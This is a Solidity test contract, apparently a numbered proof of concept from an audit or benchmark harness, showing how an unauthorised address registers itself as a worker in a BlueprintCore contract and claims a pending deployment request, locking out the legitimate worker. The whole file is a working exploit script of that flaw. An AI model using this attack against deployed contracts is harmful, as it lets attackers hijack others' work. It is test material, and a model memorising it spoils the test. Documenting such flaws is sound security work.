// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L08_r1 is ExhibitHarness {
    address internal attacker = address(0xBEEF);

    function _createDeployment(address user, bytes32 pid, string memory proposal)
        internal
        returns (bytes32 reqId)
    {
        vm.prank(user);
        reqId = blueprint.createProjectIDAndDeploymentRequest(pid, proposal, "https://example.com");
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _victim(workerAddress);
        _attacker(attacker);

        // Normal setup: legitimate worker registers public key.
        vm.prank(workerAddress);
        blueprint.setWorkerPublicKey(hex"aabbccdd");

        // Request A: legitimate worker claims it successfully (probe before).
        bytes32 projA = keccak256("projectA");
        bytes32 reqA = _createDeployment(address(0xCAFE), projA, "proposalA");
        vm.prank(workerAddress);
        bool okBefore = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projA, reqA))
        );
        assertTrue(okBefore, "legit worker could not claim fresh request before attack");

        // Request B: attacker self-registers and steals the pending request.
        bytes32 projB = keccak256("projectB");
        bytes32 reqB = _createDeployment(address(0xCAFE), projB, "proposalB");

        vm.startPrank(attacker);
        blueprint.setWorkerPublicKey(hex"deadbeef");
        blueprint.submitDeploymentRequest(projB, reqB);
        vm.stopPrank();

        // Legitimate worker can no longer claim fresh request B (probe after).
        vm.prank(workerAddress);
        bool okAfter = _probe(
            "workerSubmit",
            address(blueprint),
            abi.encodeCall(BlueprintCore.submitDeploymentRequest, (projB, reqB))
        );
        assertFalse(okAfter, "legit worker still able to claim request after attacker pickup");
    }
}
